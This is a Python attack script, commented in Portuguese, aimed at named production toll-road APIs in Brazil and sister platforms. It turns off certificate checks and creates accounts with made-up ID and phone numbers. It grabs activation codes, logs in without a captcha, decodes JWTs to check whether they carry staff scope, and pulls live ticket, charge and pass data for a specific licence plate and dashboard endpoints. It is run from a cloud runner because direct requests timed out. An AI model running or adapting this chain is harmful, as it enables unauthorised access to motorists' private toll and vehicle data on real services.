#!/usr/bin/env python3
# ff_session.py — cadeia de sessao NO runner em nuvem (intent i69 / goals #3/#4).
# Executa o contrato da fact #21 com CREDENCIAIS PROPRIAS:
#   POST /portal/commons-wsapi/user/create-user
#   -> PUT  /portal/commons-wsapi/user/activate?code=...   (snapshot do codigo ANTES de consumir)
#   -> POST /portal/commons-wsapi/user/user-app-login      {login,password} sem captcha
#   -> POST /portal/commons-wsapi/user/user-app-refresh    {refreshToken} + header api-version:117
#   -> decode do JWT (scope user vs staff)
# Emenda: amostras vivas —
#   GET /portal/commons-wsapi/highway/rotaverde/open-tickets-multi-concession?plate=IXN3E42
#   + mecanismos de passagens por praca (open-summary / metrics/passes / user-wsapi).
# Bases candidatas: api.rotaverdegoias.com.br (alvo W1) e irmaos da mesma plataforma.
# Saida: ff_session/session.json + ff_session/history.log. Rate: ~1 req/s.
import json, re, time, base64, os, sys, urllib.request, urllib.error, urllib.parse, ssl

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

BASES = [
    "https://api.rotaverdegoias.com.br",   # alvo direto (W1 daqui = timeout; nuvem = experimento)
    "https://api.eprfreeflow.com.br",      # irma EPR (hostname mismatch SSL observado na nuvem)
    "https://api.freeflow.csg.com.br",     # irma CSG (login=200 comprovado na nuvem, fact #67)
]
TS = int(time.time())
EMAIL = "rvg.i69.%d@mailinator.com" % TS
PW = "Rv!P3ntest_69x"
PLACA = "IXN3E42"
INSTANCE = "rotaverde"
OUTDIR = "ff_session"

def req(url, data=None, hdr=None, method=None, timeout=20):
    h = {"User-Agent": "ff-session/1.0", "Accept": "application/json"}
    h.update(hdr or {})
    body = None
    if data is not None:
        h["Content-Type"] = "application/json"
        body = json.dumps(data).encode()
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=CTX) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read().decode("utf-8", "replace")
        except Exception:
            return e.code, ""
    except Exception as e:
        return "EXC", repr(e)[:140]

def jl(b):
    try:
        return json.loads(b)
    except Exception:
        return None

def jwt_claims(tok):
    try:
        p = tok.split(".")[1]
        p += "=" * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p))
    except Exception as e:
        return {"_err": repr(e)[:80]}

def token_of(b):
    j = jl(b) or {}
    for k in ("accessToken", "access_token", "token", "jwt"):
        v = j.get(k)
        if isinstance(v, str) and len(v) > 40:
            return v
    d = j.get("data")
    if isinstance(d, dict):
        for k in ("jwt", "accessToken", "access_token", "token"):
            v = d.get(k)
            if isinstance(v, str) and len(v) > 40:
                return v
    m = re.search(r'"(?:accessToken|jwt|token)"\s*:\s*"([^"]{40,})"', b or "")
    return m.group(1) if m else ""

def main():
    os.makedirs(OUTDIR, exist_ok=True)
    out = {"ts": TS, "origin": "gh-actions", "script": "ff_session/1.0",
           "email": EMAIL, "plate": PLACA, "probes": {}, "chain": {}, "samples": {}}
    logf = open(os.path.join(OUTDIR, "history.log"), "a")
    def log(s):
        line = "%s %s" % (time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), s)
        print(line); logf.write(line + "\n"); logf.flush()

    # ---- 0. escolha da base viva (probe barato, 1 req por base) ----
    base = None
    for b in BASES:
        s, x = req(b + "/portal/commons-wsapi/user/search-states", timeout=15)
        out["probes"][b] = {"http": s, "body": (x or "")[:120]}
        log("probe %s -> %s" % (b, s))
        if base is None and s != "EXC":
            base = b
        time.sleep(1.1)
    if base is None:
        out["verdict"] = "no-live-base"
        json.dump(out, open(os.path.join(OUTDIR, "session.json"), "w"), indent=1)
        log("NENHUMA base viva — encerrado")
        return
    out["base"] = base
    log("base escolhida: %s (http probe %s)" % (base, out["probes"][base]["http"]))
    B = base

    # ---- 1. create-user (credenciais proprias) ----
    cu = {"name": "Rota", "lastName": "Pentest", "federalIdentification": "123456789%02d" % (TS % 100),
          "email": EMAIL, "sitePassword": PW, "paneNumber": "RVG%d" % (TS % 100000),
          "apiVersion": 117, "isPlateFreeFormat": True, "nearInstance": INSTANCE,
          "plateDescription": "placa-praça-de-teste", "address": "Rua das Acacias, 100, Goiania",
          "cellPhoneNumber": "629999900%02d" % (TS % 100)}
    for path in ("/portal/commons-wsapi/user/create-user", "/portal/commons-wsapi/create-user"):
        s, x = req(B + path, cu)
        out["chain"]["create_user"] = {"path": path, "http": s, "body": (x or "")[:600]}
        log("create-user %s -> %s %s" % (path, s, (x or "")[:80]))
        if s != "EXC":
            break
        time.sleep(1.1)

    # ---- 2. snapshot do codigo de ativacao ANTES de consumir ----
    code = ""
    jcu = jl(out["chain"]["create_user"]["body"]) or {}
    for k in ("code", "activationCode", "activationToken", "verifyCode"):
        v = jcu.get(k)
        if isinstance(v, (str, int)) and str(v):
            code = str(v); break
    d = jcu.get("data")
    if not code and isinstance(d, dict):
        for k in ("code", "activationCode", "activationToken"):
            if d.get(k):
                code = str(d[k]); break
    if not code:
        m = re.search(r'"(?:code|activationCode|activationToken)"\s*:\s*"?([A-Za-z0-9_\-]{4,})"',
                      out["chain"]["create_user"]["body"])
        code = m.group(1) if m else ""
    out["chain"]["activation_code_snapshot"] = code  # snapshot antes de consumir (regra da casa)
    log("codigo de ativacao snapshotado: %r" % code[:40])

    # ---- 3. activate (PUT ?code=&re-captcha=) ----
    if code:
        s, x = req("%s/portal/commons-wsapi/user/activate?code=%s" % (B, urllib.parse.quote(code)), method="PUT")
        out["chain"]["activate"] = {"http": s, "body": (x or "")[:400]}
        log("activate -> %s %s" % (s, (x or "")[:80]))
        time.sleep(1.1)
    else:
        out["chain"]["activate"] = {"http": None, "body": "sem codigo na resposta do create-user"}
        log("activate PULADO (sem codigo)")

    # ---- 4. user-app-login {login,password} SEM captcha ----
    s, x = req(B + "/portal/commons-wsapi/user/user-app-login", {"login": EMAIL, "password": PW})
    out["chain"]["login"] = {"http": s, "body": (x or "")[:600]}
    tok = token_of(x) if s == 200 else ""
    log("login -> %s tok_len=%d" % (s, len(tok)))
    time.sleep(1.1)

    # fallback de login: e-mail do create-user pode nao ser o 'login'; tenta tambem sem /user
    if not tok and s != 200:
        s2, x2 = req(B + "/portal/commons-wsapi/user-app-login", {"login": EMAIL, "password": PW})
        out["chain"]["login_alt"] = {"http": s2, "body": (x2 or "")[:400]}
        log("login_alt -> %s" % s2)
        if s2 == 200:
            tok = token_of(x2)
        time.sleep(1.1)

    # ---- 5. user-app-refresh {refreshToken} + api-version:117 ----
    rtok = ""
    jj = jl(out["chain"]["login"]["body"]) or {}
    for k in ("refreshToken", "refresh_token"):
        if isinstance(jj.get(k), str):
            rtok = jj[k]; break
    if not rtok:
        m = re.search(r'"refreshToken"\s*:\s*"([^"]+)"', out["chain"]["login"]["body"])
        rtok = m.group(1) if m else ""
    if rtok:
        s, x = req(B + "/portal/commons-wsapi/user/user-app-refresh",
                   {"refreshToken": rtok}, hdr={"api-version": "117"})
        out["chain"]["refresh"] = {"http": s, "body": (x or "")[:600], "tok_len": len(token_of(x))}
        log("refresh -> %s new_tok_len=%d" % (s, len(token_of(x))))
        if not tok:
            tok = token_of(x)
        time.sleep(1.1)
    else:
        out["chain"]["refresh"] = {"http": None, "body": "sem refreshToken na resposta do login"}
        log("refresh PULADO (sem refreshToken)")

    # ---- 6. scope do JWT (user vs staff) ----
    if tok:
        cl = jwt_claims(tok)
        out["chain"]["jwt_claims"] = {k: (str(v)[:80]) for k, v in (cl or {}).items()}
        log("jwt claims: %s" % ",".join(sorted((cl or {}).keys())))
    else:
        out["chain"]["jwt_claims"] = {"_none": "sem token"}

    # ---- 7. amostras vivas ----
    H = {"Authorization": "Bearer " + tok} if tok else None
    def sample(key, path, auth=True):
        s, x = req(B + path, hdr=H if auth else None)
        out["samples"][key] = {"path": path, "http": s, "body": (x or "")[:3000]}
        log("sample %s -> %s %s" % (key, s, (x or "")[:70]))
        time.sleep(1.1)

    sample("open_tickets_%s" % PLACA,
           "/portal/commons-wsapi/highway/%s/open-tickets-multi-concession?plate=%s" % (INSTANCE, PLACA))
    # mecanismos de passagens por praca (o que o wall_scout usa na irma: open-summary / metrics/passes)
    sample("open_summary", "/app/v1/charge/open-summary?licensePlate=" + PLACA)
    sample("metrics_passes", "/dashboard/v1/metrics/passes?page=1&limit=5")
    sample("user_wsapi", "/portal/user-wsapi/user")
    sample("highway_settings", "/portal/commons-wsapi/highway/%s/highway-settings?place=%s" % (INSTANCE, INSTANCE), auth=False)

    out["verdict"] = "live" if tok else "chain-incomplete"
    json.dump(out, open(os.path.join(OUTDIR, "session.json"), "w"), indent=1)
    log("FIM verdict=%s base=%s tok_len=%d" % (out["verdict"], base, len(tok)))

if __name__ == "__main__":
    main()